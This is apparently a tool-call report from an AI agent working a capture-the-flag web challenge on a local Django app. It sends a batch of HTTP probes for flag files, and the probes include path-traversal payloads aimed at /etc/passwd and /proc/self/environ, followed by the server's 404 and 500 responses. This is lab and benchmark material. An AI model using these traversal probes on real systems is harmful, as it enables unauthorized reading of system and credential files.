# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-9
- **Identifier**: direct_flag_paths
- **Call ID**: 3IxE4hIBvlj7EgAetjuYRB1CGZK

## Parameters

Parameter generation took **5.97s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "batch_do_http_request",
  "identifier": "direct_flag_paths",
  "call_expectations": "~5s, expect 200 or 404 or 500 for flag paths; 200 = flag found, 500 = file exists but read error, 404 = not found; keyword 'flag' to highlight in responses",
  "params": {
    "base-url": "http://127.0.0.1:32831",
    "method": "GET",
    "redirect-times": 0,
    "timeout": 10,
    "concurrent": 5,
    "keyword": "flag",
    "max-body-size": 2048
  }
}
```

<|TOOL_PARAM_paths_MarkC|>
/flag
/flag.txt
/flag/
/app/flag
/app/flag.txt
/home/flag
/home/flag.txt
/root/flag
/static/../flag
/static/../../flag.txt
/static/../../../etc/passwd
/static/../../../../proc/self/environ
/static/....//flag
/accounts/register/step1/../../../flag
/ssti_secret_art_gallery/flag
<|TOOL_PARAM_paths_END_MarkC|>
``````````

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32831
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 2048
method: GET
paths: |-
    /flag
    /flag.txt
    /flag/
    /app/flag
    /app/flag.txt
    /home/flag
    /home/flag.txt
    /root/flag
    /static/../flag
    /static/../../flag.txt
    /static/../../../etc/passwd
    /static/../../../../proc/self/environ
    /static/....//flag
    /accounts/register/step1/../../../flag
    /ssti_secret_art_gallery/flag
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 15
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/15] /flag.txt -> Status: 404, Size: 2349 bytes
[info] [4/15] /app/flag -> Status: 404, Size: 2349 bytes
[info] [1/15] /flag -> Status: 404, Size: 2337 bytes
[info] [5/15] /app/flag.txt -> Status: 404, Size: 2361 bytes
[info] [3/15] /flag/ -> Status: 404, Size: 2340 bytes
[info] [10/15] /static/../../flag.txt -> Status: 500, Size: 59 bytes
[info] [7/15] /home/flag.txt -> Status: 404, Size: 2364 bytes
[info] [6/15] /home/flag -> Status: 404, Size: 2352 bytes
[info] [8/15] /root/flag -> Status: 404, Size: 2352 bytes
[info] [9/15] /static/../flag -> Status: 500, Size: 59 bytes
[info] [11/15] /static/../../../etc/passwd -> Status: 500, Size: 59 bytes
[info] [12/15] /static/../../../../proc/self/environ -> Status: 500, Size: 59 bytes
[info] [13/15] /static/....//flag -> Status: 404, Size: 0 bytes
[info] [14/15] /accounts/register/step1/../../../flag -> Status: 404, Size: 3592 bytes
[info] [15/15] /ssti_secret_art_gallery/flag -> Status: 404, Size: 2409 bytes
[info] === Batch Request Summary ===
[info] Total: 15, Success: 15, Filtered: 0, Errors: 0
[info] Request #2: Found keyword 'flag' in response
[info] Request #2: Found keyword 'flag' in response
[info] Request #2: Found keyword 'flag' in response
[info] Request #4: Found keyword 'flag' in response
[info] Request #4: Found keyword 'flag' in response
[info] Request #4: Found keyword 'flag' in response
[info] Request #1: Found keyword 'flag' in response
[info] Request #1: Found keyword 'flag' in response
[info] Request #1: Found keyword 'flag' in response
[info] Request #5: Found keyword 'flag' in response
[info] Request #5: Found keyword 'flag' in response
[info] Request #5: Found keyword 'flag' in response
[info] Request #3: Found keyword 'flag' in response
[info] Request #3: Found keyword 'flag' in response
[info] Request #3: Found keyword 'flag' in response
[info] Request #7: Found keyword 'flag' in response
[info] Request #7: Found keyword 'flag' in response
[info] Request #7: Found keyword 'flag' in response
[info] Request #6: Found keyword 'flag' in response
[info] Request #6: Found keyword 'flag' in response
[info] Request #6: Found keyword 'flag' in response
[info] Request #8: Found keyword 'flag' in response
[info] Request #8: Found keyword 'flag' in response
[info] Request #8: Found keyword 'flag' in response
[info] Request #13: Found keyword 'flag' in response
[info] Request #13: Found keyword 'flag' in response
[info] Request #13: Found keyword 'flag' in response
[info] Request #14: Found keyword 'flag' in response
[info] Request #14: Found keyword 'flag' in response
[info] Request #14: Found keyword 'flag' in response
[info] Request #15: Found keyword 'flag' in response
[info] Request #15: Found keyword 'flag' in response
[info] Request #15: Found keyword 'flag' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3167008951.txt
[info] === Batch HTTP Request Results ===
Total Requests: 15
Successful: 15
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /flag.txt
Status: 404
Size: 2349 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 2349

<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <title>Page not found at /flag.txt</title>
  <meta name="robots" content="NONE,NOARCHIVE">
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background:#eee; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; margin-bottom:.4em; }
    h1 span { font-size:60%; color:#666; font-weight:normal; }
    table { border:none; border-collapse: collapse; width:100%; }
    td, th { vertical-align:top; padding:2px 3px; }
    th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    #info { background:#f6f6f6; }
    #info ol { margin: 0.5em 4em; }
    #info ol li { font-family: monospace; }
    #summary { background: #ffc; }
    #explanation { background:#eee; border-bottom: 0px none; }
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
  </style>
</head>
<body>
  <div id="summary">
    <h1>Page not found <span>(404)</span></h1>
    
    <table class="meta">
      <tr>
        <th>Request Method:</th>
        <td>GET</td>
      </tr>
      <tr>
        <th>Request URL:</th>
        <td>http://127.0.0.1:32831/flag.txt</td>
      </tr>
      
    </table>
  </div>
  <div id="info">
    
      <p>
      Using the URLconf defined in <code>ssti_secret_art_gallery.urls</code>,
      Django tried these URL patterns, in this order:
      </p>
      <ol>
        
          <li>
            
                accounts/
                
            
          </li>
        
          <li>
            
                
          
... (truncated)

Keyword Match [flag]:
  12 | <html lang="en">
  13 | <head>
  14 |   <meta http-equiv="content-type" content="text/html; charset=utf-8">
  15 >   <title>Page not found at /flag.txt</title>
                                    ^~~~~          
  16 |   <meta name="robots" content="NONE,NOARCHIVE">
  17 |   <style type="text/css">
  18 |     html * { padding:0; margin:0; }


Keyword Match [flag]:
  44 |       </tr>
  45 |       <tr>
  46 |         <th>Request URL:</th>
  47 >         <td>http://127.0.0.1:32831/flag.txt</td>
                                           ^~~~~       
  48 |       </tr>
  49 |       
  50 |     </table>


Keyword Match [flag]:
  81 |       </ol>
  82 |       <p>
  83 |         
  84 >           The current path, <code>flag.txt</code>,
                                          ^~~~~          
  85 |         
  86 |         didn’t match any of these.
  87 |       </p>


--- Request #4 ---
Path: /app/flag
Status: 404
Size: 2349 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 2349

<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <title>Page not found at /app/flag</title>
  <meta name="robots" content="NONE,NOARCHIVE">
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background:#eee; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; margin-bottom:.4em; }
    h1 span { font-size:60%; color:#666; font-weight:normal; }
    table { border:none; border-collapse: collapse; width:100%; }
    td, th { vertical-align:top; padding:2px 3px; }
    th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    #info { background:#f6f6f6; }
    #info ol { margin: 0.5em 4em; }
    #info ol li { font-family: monospace; }
    #summary { background: #ffc; }
    #explanation { background:#eee; border-bottom: 0px none; }
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
  </style>
</head>
<body>
  <div id="summary">
    <h1>Page not found <span>(404)</span></h1>
    
    <table class="meta">
      <tr>
        <th>Request Method:</th>
        <td>GET</td>
      </tr>
      <tr>
        <th>Request URL:</th>
        <td>http://127.0.0.1:32831/app/flag</td>
      </tr>
      
    </table>
  </div>
  <div id="info">
    
      <p>
      Using the URLconf defined in <code>ssti_secret_art_gallery.urls</code>,
      Django tried these URL patterns, in this order:
      </p>
      <ol>
        
          <li>
            
                accounts/
                
            
          </li>
        
          <li>
            
                
          
... (truncated)

Keyword Match [flag]:
  12 | <html lang="en">
  13 | <head>
  14 |   <meta http-equiv="content-type" content="text/html; charset=utf-8">
  15 >   <title>Page not found at /app/flag</title>
                                        ^~~~~      
  16 |   <meta name="robots" content="NONE,NOARCHIVE">
  17 |   <style type="text/css">
  18 |     html * { padding:0; margin:0; }


Keyword Match [flag]:
  44 |       </tr>
  45 |       <tr>
  46 |         <th>Request URL:</th>
  47 >         <td>http://127.0.0.1:32831/app/flag</td>
                                               ^~~~~   
  48 |       </tr>
  49 |       
  50 |     </table>


Keyword Match [flag]:
  81 |       </ol>
  82 |       <p>
  83 |         
  84 >           The current path, <code>app/flag</code>,
                                              ^~~~~      
  85 |         
  86 |         didn’t match any of these.
  87 |       </p>


--- Request #1 ---
Path: /flag
Status: 404
Size: 2337 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 2337

<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <title>Page not found at /flag</title>
  <meta name="robots" content="NONE,NOARCHIVE">
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background:#eee; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; margin-bottom:.4em; }
    h1 span { font-size:60%; color:#666; font-weight:normal; }
    table { border:none; border-collapse: collapse; width:100%; }
    td, th { vertical-align:top; padding:2px 3px; }
    th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    #info { background:#f6f6f6; }
    #info ol { margin: 0.5em 4em; }
    #info ol li { font-family: monospace; }
    #summary { background: #ffc; }
    #explanation { background:#eee; border-bottom: 0px none; }
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
  </style>
</head>
<body>
  <div id="summary">
    <h1>Page not found <span>(404)</span></h1>
    
    <table class="meta">
      <tr>
        <th>Request Method:</th>
        <td>GET</td>
      </tr>
      <tr>
        <th>Request URL:</th>
        <td>http://127.0.0.1:32831/flag</td>
      </tr>
      
    </table>
  </div>
  <div id="info">
    
      <p>
      Using the URLconf defined in <code>ssti_secret_art_gallery.urls</code>,
      Django tried these URL patterns, in this order:
      </p>
      <ol>
        
          <li>
            
                accounts/
                
            
          </li>
        
          <li>
            
                
                
 
... (truncated)

Keyword Match [flag]:
  12 | <html lang="en">
  13 | <head>
  14 |   <meta http-equiv="content-type" content="text/html; charset=utf-8">
  15 >   <title>Page not found at /flag</title>
                                    ^~~~~      
  16 |   <meta name="robots" content="NONE,NOARCHIVE">
  17 |   <style type="text/css">
  18 |     html * { padding:0; margin:0; }


Keyword Match [flag]:
  44 |       </tr>
  45 |       <tr>
  46 |         <th>Request URL:</th>
  47 >         <td>http://127.0.0.1:32831/flag</td>
                                           ^~~~~   
  48 |       </tr>
  49 |       
  50 |     </table>


Keyword Match [flag]:
  81 |       </ol>
  82 |       <p>
  83 |         
  84 >           The current path, <code>flag</code>,
                                          ^~~~~      
  85 |         
  86 |         didn’t match any of these.
  87 |       </p>


--- Request #5 ---
Path: /app/flag.txt
Status: 404
Size: 2361 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 2361

<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <title>Page not found at /app/flag.txt</title>
  <meta name="robots" content="NONE,NOARCHIVE">
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background:#eee; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; margin-bottom:.4em; }
    h1 span { font-size:60%; color:#666; font-weight:normal; }
    table { border:none; border-collapse: collapse; width:100%; }
    td, th { vertical-align:top; padding:2px 3px; }
    th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    #info { background:#f6f6f6; }
    #info ol { margin: 0.5em 4em; }
    #info ol li { font-family: monospace; }
    #summary { background: #ffc; }
    #explanation { background:#eee; border-bottom: 0px none; }
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
  </style>
</head>
<body>
  <div id="summary">
    <h1>Page not found <span>(404)</span></h1>
    
    <table class="meta">
      <tr>
        <th>Request Method:</th>
        <td>GET</td>
      </tr>
      <tr>
        <th>Request URL:</th>
        <td>http://127.0.0.1:32831/app/flag.txt</td>
      </tr>
      
    </table>
  </div>
  <div id="info">
    
      <p>
      Using the URLconf defined in <code>ssti_secret_art_gallery.urls</code>,
      Django tried these URL patterns, in this order:
      </p>
      <ol>
        
          <li>
            
                accounts/
                
            
          </li>
        
          <li>
            
                
  
... (truncated)

Keyword Match [flag]:
  12 | <html lang="en">
  13 | <head>
  14 |   <meta http-equiv="content-type" content="text/html; charset=utf-8">
  15 >   <title>Page not found at /app/flag.txt</title>
                                        ^~~~~          
  16 |   <meta name="robots" content="NONE,NOARCHIVE">
  17 |   <style type="text/css">
  18 |     html * { padding:0; margin:0; }


Keyword Match [flag]:
  44 |       </tr>
  45 |       <tr>
  46 |         <th>Request URL:</th>
  47 >         <td>http://127.0.0.1:32831/app/flag.txt</td>
                                               ^~~~~       
  48 |       </tr>
  49 |       
  50 |     </table>


Keyword Match [flag]:
  81 |       </ol>
  82 |       <p>
  83 |         
  84 >           The current path, <code>app/flag.txt</code>,
                                              ^~~~~          
  85 |         
  86 |         didn’t match any of these.
  87 |       </p>


--- Request #3 ---
Path: /flag/
Status: 404
Size: 2340 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 2340

<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <title>Page not found at /flag/</title>
  <meta name="robots" content="NONE,NOARCHIVE">
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background:#eee; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; margin-bottom:.4em; }
    h1 span { font-size:60%; color:#666; font-weight:normal; }
    table { border:none; border-collapse: collapse; width:100%; }
    td, th { vertical-align:top; padding:2px 3px; }
    th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    #info { background:#f6f6f6; }
    #info ol { margin: 0.5em 4em; }
    #info ol li { font-family: monospace; }
    #summary { background: #ffc; }
    #explanation { background:#eee; border-bottom: 0px none; }
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
  </style>
</head>
<body>
  <div id="summary">
    <h1>Page not found <span>(404)</span></h1>
    
    <table class="meta">
      <tr>
        <th>Request Method:</th>
        <td>GET</td>
      </tr>
      <tr>
        <th>Request URL:</th>
        <td>http://127.0.0.1:32831/flag/</td>
      </tr>
      
    </table>
  </div>
  <div id="info">
    
      <p>
      Using the URLconf defined in <code>ssti_secret_art_gallery.urls</code>,
      Django tried these URL patterns, in this order:
      </p>
      <ol>
        
          <li>
            
                accounts/
                
            
          </li>
        
          <li>
            
                
                
... (truncated)

Keyword Match [flag]:
  12 | <html lang="en">
  13 | <head>
  14 |   <meta http-equiv="content-type" content="text/html; charset=utf-8">
  15 >   <title>Page not found at /flag/</title>
                                    ^~~~~       
  16 |   <meta name="robots" content="NONE,NOARCHIVE">
  17 |   <style type="text/css">
  18 |     html * { padding:0; margin:0; }


Keyword Match [flag]:
  44 |       </tr>
  45 |       <tr>
  46 |         <th>Request URL:</th>
  47 >         <td>http://127.0.0.1:32831/flag/</td>
                                           ^~~~~    
  48 |       </tr>
  49 |       
  50 |     </table>


Keyword Match [flag]:
  81 |       </ol>
  82 |       <p>
  83 |         
  84 >           The current path, <code>flag/</code>,
                                          ^~~~~       
  85 |         
  86 |         didn’t match any of these.
  87 |       </p>


--- Request #10 ---
Path: /static/../../flag.txt
Status: 500
Size: 59 bytes
HTTPS: false
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/plain
Content-Length: 59

A server error occurred.  Please contact the administrator.

--- Request #7 ---
Path: /home/flag.txt
Status: 404
Size: 2364 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 2364

<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <title>Page not found at /home/flag.txt</title>
  <meta name="robots" content="NONE,NOARCHIVE">
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background:#eee; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; margin-bottom:.4em; }
    h1 span { font-size:60%; color:#666; font-weight:normal; }
    table { border:none; border-collapse: collapse; width:100%; }
    td, th { vertical-align:top; padding:2px 3px; }
    th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    #info { background:#f6f6f6; }
    #info ol { margin: 0.5em 4em; }
    #info ol li { font-family: monospace; }
    #summary { background: #ffc; }
    #explanation { background:#eee; border-bottom: 0px none; }
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
  </style>
</head>
<body>
  <div id="summary">
    <h1>Page not found <span>(404)</span></h1>
    
    <table class="meta">
      <tr>
        <th>Request Method:</th>
        <td>GET</td>
      </tr>
      <tr>
        <th>Request URL:</th>
        <td>http://127.0.0.1:32831/home/flag.txt</td>
      </tr>
      
    </table>
  </div>
  <div id="info">
    
      <p>
      Using the URLconf defined in <code>ssti_secret_art_gallery.urls</code>,
      Django tried these URL patterns, in this order:
      </p>
      <ol>
        
          <li>
            
                accounts/
                
            
          </li>
        
          <li>
            
                

... (truncated)

Keyword Match [flag]:
  12 | <html lang="en">
  13 | <head>
  14 |   <meta http-equiv="content-type" content="text/html; charset=utf-8">
  15 >   <title>Page not found at /home/flag.txt</title>
                                         ^~~~~          
  16 |   <meta name="robots" content="NONE,NOARCHIVE">
  17 |   <style type="text/css">
  18 |     html * { padding:0; margin:0; }


Keyword Match [flag]:
  44 |       </tr>
  45 |       <tr>
  46 |         <th>Request URL:</th>
  47 >         <td>http://127.0.0.1:32831/home/flag.txt</td>
                                                ^~~~~       
  48 |       </tr>
  49 |       
  50 |     </table>


Keyword Match [flag]:
  81 |       </ol>
  82 |       <p>
  83 |         
  84 >           The current path, <code>home/flag.txt</code>,
                                               ^~~~~          
  85 |         
  86 |         didn’t match any of these.
  87 |       </p>


--- Request #6 ---
Path: /home/flag
Status: 404
Size: 2352 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 2352

<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <title>Page not found at /home/flag</title>
  <meta name="robots" content="NONE,NOARCHIVE">
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background:#eee; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; margin-bottom:.4em; }
    h1 span { font-size:60%; color:#666; font-weight:normal; }
    table { border:none; border-collapse: collapse; width:100%; }
    td, th { vertical-align:top; padding:2px 3px; }
    th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    #info { background:#f6f6f6; }
    #info ol { margin: 0.5em 4em; }
    #info ol li { font-family: monospace; }
    #summary { background: #ffc; }
    #explanation { background:#eee; border-bottom: 0px none; }
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
  </style>
</head>
<body>
  <div id="summary">
    <h1>Page not found <span>(404)</span></h1>
    
    <table class="meta">
      <tr>
        <th>Request Method:</th>
        <td>GET</td>
      </tr>
      <tr>
        <th>Request URL:</th>
        <td>http://127.0.0.1:32831/home/flag</td>
      </tr>
      
    </table>
  </div>
  <div id="info">
    
      <p>
      Using the URLconf defined in <code>ssti_secret_art_gallery.urls</code>,
      Django tried these URL patterns, in this order:
      </p>
      <ol>
        
          <li>
            
                accounts/
                
            
          </li>
        
          <li>
            
                
        
... (truncated)

Keyword Match [flag]:
  12 | <html lang="en">
  13 | <head>
  14 |   <meta http-equiv="content-type" content="text/html; charset=utf-8">
  15 >   <title>Page not found at /home/flag</title>
                                         ^~~~~      
  16 |   <meta name="robots" content="NONE,NOARCHIVE">
  17 |   <style type="text/css">
  18 |     html * { padding:0; margin:0; }


Keyword Match [flag]:
  44 |       </tr>
  45 |       <tr>
  46 |         <th>Request URL:</th>
  47 >         <td>http://127.0.0.1:32831/home/flag</td>
                                                ^~~~~   
  48 |       </tr>
  49 |       
  50 |     </table>


Keyword Match [flag]:
  81 |       </ol>
  82 |       <p>
  83 |         
  84 >           The current path, <code>home/flag</code>,
                                               ^~~~~      
  85 |         
  86 |         didn’t match any of these.
  87 |       </p>


--- Request #8 ---
Path: /root/flag
Status: 404
Size: 2352 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 2352

<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <title>Page not found at /root/flag</title>
  <meta name="robots" content="NONE,NOARCHIVE">
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background:#eee; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; margin-bottom:.4em; }
    h1 span { font-size:60%; color:#666; font-weight:normal; }
    table { border:none; border-collapse: collapse; width:100%; }
    td, th { vertical-align:top; padding:2px 3px; }
    th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    #info { background:#f6f6f6; }
    #info ol { margin: 0.5em 4em; }
    #info ol li { font-family: monospace; }
    #summary { background: #ffc; }
    #explanation { background:#eee; border-bottom: 0px none; }
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
  </style>
</head>
<body>
  <div id="summary">
    <h1>Page not found <span>(404)</span></h1>
    
    <table class="meta">
      <tr>
        <th>Request Method:</th>
        <td>GET</td>
      </tr>
      <tr>
        <th>Request URL:</th>
        <td>http://127.0.0.1:32831/root/flag</td>
      </tr>
      
    </table>
  </div>
  <div id="info">
    
      <p>
      Using the URLconf defined in <code>ssti_secret_art_gallery.urls</code>,
      Django tried these URL patterns, in this order:
      </p>
      <ol>
        
          <li>
            
                accounts/
                
            
          </li>
        
          <li>
            
                
        
... (truncated)

Keyword Match [flag]:
  12 | <html lang="en">
  13 | <head>
  14 |   <meta http-equiv="content-type" content="text/html; charset=utf-8">
  15 >   <title>Page not found at /root/flag</title>
                                         ^~~~~      
  16 |   <meta name="robots" content="NONE,NOARCHIVE">
  17 |   <style type="text/css">
  18 |     html * { padding:0; margin:0; }


Keyword Match [flag]:
  44 |       </tr>
  45 |       <tr>
  46 |         <th>Request URL:</th>
  47 >         <td>http://127.0.0.1:32831/root/flag</td>
                                                ^~~~~   
  48 |       </tr>
  49 |       
  50 |     </table>


Keyword Match [flag]:
  81 |       </ol>
  82 |       <p>
  83 |         
  84 >           The current path, <code>root/flag</code>,
                                               ^~~~~      
  85 |         
  86 |         didn’t match any of these.
  87 |       </p>


--- Request #9 ---
Path: /static/../flag
Status: 500
Size: 59 bytes
HTTPS: false
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/plain
Content-Length: 59

A server error occurred.  Please contact the administrator.

--- Request #11 ---
Path: /static/../../../etc/passwd
Status: 500
Size: 59 bytes
HTTPS: false
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/plain
Content-Length: 59

A server error occurred.  Please contact the administrator.

--- Request #12 ---
Path: /static/../../../../proc/self/environ
Status: 500
Size: 59 bytes
HTTPS: false
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/plain
Content-Length: 59

A server error occurred.  Please contact the administrator.

--- Request #13 ---
Path: /static/....//flag
Status: 404
Size: 0 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 1891

<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <title>Page not found at /static/....//flag</title>
  <meta name="robots" content="NONE,NOARCHIVE">
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background:#eee; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; margin-bottom:.4em; }
    h1 span { font-size:60%; color:#666; font-weight:normal; }
    table { border:none; border-collapse: collapse; width:100%; }
    td, th { vertical-align:top; padding:2px 3px; }
    th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    #info { background:#f6f6f6; }
    #info ol { margin: 0.5em 4em; }
    #info ol li { font-family: monospace; }
    #summary { background: #ffc; }
    #explanation { background:#eee; border-bottom: 0px none; }
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
  </style>
</head>
<body>
  <div id="summary">
    <h1>Page not found <span>(404)</span></h1>
    <pre class="exception_value">&#x27;....//flag&#x27; could not be found</pre>
    <table class="meta">
      <tr>
        <th>Request Method:</th>
        <td>GET</td>
      </tr>
      <tr>
        <th>Request URL:</th>
        <td>http://127.0.0.1:32831/static/....//flag</td>
      </tr>
      
      <tr>
        <th>Raised by:</th>
        <td>django.views.static.serve</td>
      </tr>
      
    </table>
  </div>
  <div id="info">
    
  </div>

  <div id="explanation">
    <p>
      You’re seeing this error because you have <code>DEBUG = True</code> in
      your Django settings file. Change that to <code>False</code>, and Django
      will display a standard 404 page.
    </p>
  
... (truncated)

Keyword Match [flag]:
   9 | <html lang="en">
  10 | <head>
  11 |   <meta http-equiv="content-type" content="text/html; charset=utf-8">
  12 >   <title>Page not found at /static/....//flag</title>
                                                 ^~~~~      
  13 |   <meta name="robots" content="NONE,NOARCHIVE">
  14 |   <style type="text/css">
  15 |     html * { padding:0; margin:0; }


Keyword Match [flag]:
  33 | <body>
  34 |   <div id="summary">
  35 |     <h1>Page not found <span>(404)</span></h1>
  36 >     <pre class="exception_value">&#x27;....//flag&#x27; could not be found</pre>
                                                     ^~~~~                             
  37 |     <table class="meta">
  38 |       <tr>
  39 |         <th>Request Method:</th>


Keyword Match [flag]:
  41 |       </tr>
  42 |       <tr>
  43 |         <th>Request URL:</th>
  44 >         <td>http://127.0.0.1:32831/static/....//flag</td>
